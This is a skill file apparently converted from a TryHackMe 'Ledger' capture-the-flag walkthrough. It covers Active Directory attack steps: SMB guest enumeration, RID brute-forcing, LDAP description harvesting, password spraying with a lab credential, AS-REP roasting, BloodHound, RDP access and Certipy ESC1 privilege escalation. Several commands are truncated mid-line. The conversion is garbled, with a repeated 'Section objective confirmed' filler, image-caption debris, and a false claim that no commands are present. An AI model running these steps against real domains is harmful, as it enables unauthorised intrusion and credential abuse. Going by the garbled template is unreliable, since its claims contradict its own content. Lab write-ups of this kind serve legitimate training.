---
id: challenge-ledger-tryhackme-walkthrough-23dffb
name: Ledger — TryHackMe Walkthrough
description: > Source: https://medium.com/@NTHSec/ledger-tryhackme-walkthrough-21d6013ec761 [Tryhackme](https://medium-com.translate.goog/tag/tryhackme?source=post_page---header_tags--21d6013ec761------------------------------------------&_x_tr_sl=auto&_x_tr_tl=en&_x_tr_hl=en) [Cybersecurity](https://medium-com.translate.goog/tag/cybersecurity?source=post_page---header_tags--21d6013ec761------------------------------------------&_x_tr_sl=auto&_x_tr_tl=en&_x_tr_hl=en) [Ethical Hacking](https://medium-com.translate.goog/tag/ethical-hacking?source=post_page---header_tags--21d6013ec761-------------------------
category: web
triggers: [ledger tryhackme walkthrough, web, ledger, tryhackme, walkthrough]
tools: [curl]
artifacts: [.txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: url-writeups4-2026-12-03-42c3f7984b0f
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Ledger — TryHackMe Walkthrough

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `url-writeups4-2026-12-03-42c3f7984b0f.json` (`TECH-A93327DB99A80992`)
**Source validation:** `imported`

## When to use

- Ledger — TryHackMe Walkthrough
- web

## Steps

### 1. Enumeration / Info Gathering

Initial nmap scanning revealed a Windows domain controller with the usual suspects: DNS (53), Kerberos (88), RPC (135), SMB (445), LDAP (389/636), and RDP (3389). The domain identified as `thm.local` with hostname` labyrinth.thm.local`. Starting Nmap 7.95 ( <https://nmap.org> ) at 2025-08-29 20:54 EDT Nmap scan report for 10.201.64.95 Host is up (0.14s latency). Not shown: 986 closed tcp ports (reset) PORT STATE SERVICE VERSION 53/tcp open domain Simple DNS Plus 80/tcp open http Microsoft IIS httpd 10.0 |_http-title: IIS Windows Server | http-methods: |_ Potentially risky methods: TRACE |_http-server-header: Microsoft-IIS/10.0 88/tcp open kerberos-sec Microsoft Windows Kerberos (server time:

**Expected:** Section objective confirmed.

### 2. SMB

First thing I’m going to look at is null authentication and guest auth before looking at the web servers We do get authentication as a guest, but the shares don’t really give anything important. We can come back to this as a last resort to enumerate, but out of all the default shares this one probably isn’t going to be anything good. ┌──(kali㉿kali)-[~/THM/Ledger] └─$ nxc smb 10.201.64.95 -u 'Guest' -p '' --shares SMB 10.201.64.95 445 LABYRINTH [*] Windows 10 / Server 2019 Build 17763 x64 (name:LABYRINTH) (domain:thm.local) (signing:True) (SMBv1:False) SMB 10.201.64.95 445 LABYRINTH [+] thm.local\\Guest: SMB 10.201.64.95 445 LABYRINTH [*] Enumerated shares SMB 10.201.64.95 445 LABYRINTH Share

**Expected:** Section objective confirmed.

### 3. HTTP

┌──(kali㉿kali)-[~/THM/Ledger] └─$ gobuster dir -u <http://10.201.64.95/> -w /usr/share/wordlists/dirb/big.txt -t 40 =============================================================== Gobuster v3.6 by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart) =============================================================== [+] Url: <http://10.201.64.95/> [+] Method: GET [+] Threads: 40 [+] Wordlist: /usr/share/wordlists/dirb/big.txt [+] Negative Status codes: 404 [+] User Agent: gobuster/3.6 [+] Timeout: 10s =============================================================== Starting gobuster in directory enumeration mode =============================================================== /aspnet_client

**Expected:** Section objective confirmed.

### 4. General AD Attacks

Since we have Guest authentication, that is kind of all we need to start launching some attacks. For example, we can find a HUGE list of users by rid-bruting Press enter or click to view image in full size We can create user list with the following command: grep "SidTypeUser" users.txt | cut -d '\' -f2 | cut -d ' ' -f1 > newusers.txt The list of users doesn’t help us a _ton_ at this point. We could do some password guessing attempts (Season + Year + Special Char) but I’m going to hold off at this point. I’m going to see if I can fire off other attacks. Hmm, asreproasting and kerberoasting don’t work Press enter or click to view image in full size

**Expected:** Section objective confirmed.

### 5. LDAPSearch

ldapsearch -x -H ldap://10.10.161.74 -b "dc=thm,dc=local" > ldapsearch.txt Press enter or click to view image in full size We get a bunch of information back including Descriptions of user objects cat ldapsearch.txt | grep description

**Expected:** Section objective confirmed.

### 6. Exploitation

FINALLY we have a password. We can spray this across the network and we find two valid logins! Woohoo! Press enter or click to view image in full size ### SMB Enumeration part two Press enter or click to view image in full size ### Bloodhound nxc ldap labyrinth.thm.local -u IVY_WILLIS -p 'CHANGEME2023!' --bloodhound --dns-server 10.201.64.95 -c all ### ASReproasting We get a bunch of hashes but none of them crack unfortunately ┌──(kali㉿kali)-[~/THM/Ledger] └─$ nxc ldap labyrinth.thm.local -u IVY_WILLIS -p 'CHANGEME2023!' --asreproast hash.txt LDAP 10.201.64.95 389 LABYRINTH [*] Windows 10 / Server 2019 Build 17763 (name:LABYRINTH) (domain:thm.local) (signing:None) (channel binding:Never) LDA

**Expected:** Section objective confirmed.

### 7. SUSANNA_MCKNIGHT PWNED

Checking RDP on our cred users we find we actually have RDP access w/ susanna! Press enter or click to view image in full size This is confirmed by bloodhound (notice she is a part of the Remote Desktop Users group):

**Expected:** Section objective confirmed.

### 8. Lateral Movement

Anywho, we can RDP in as Susanna and get user flag. Press enter or click to view image in full size In the users folder we find one other user, Bradley_Ortiz In Bloodhound, we find this relationship, which makes me think we can create a malicious OU. Maybe we can try that, but first I want to try laterally moving to that other DA.

**Expected:** Section objective confirmed.

### 9. PrivEsc

For PrivEsc, we can actually callback to the HTTPS CA Authority! How could I forget! We can use Certipy to locate any vulnerable CA templates that may be present on the DC. certipy-ad find -u SUSANNA_MCKNIGHT -p 'CHANGEME2023!' -dc-ip 10.201.64.95 -target thm.local -vulnerable -enabled Press enter or click to view image in full size It’s vulnerable to ESC1! — [https://viperone.gitbook.io/pentest-everything/everything/everything-active-directory/adcs/esc1](https://translate.google.com/website?sl=auto&tl=en&hl=en&u=https://viperone.gitbook.io/pentest-everything/everything/everything-active-directory/adcs/esc1) certipy-ad req -u 'SUSANNA_MCKNIGHT@thm.local' -p 'CHANGEME2023!' \\ -ca 'thm-LABYRI

**Expected:** Section objective confirmed.

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
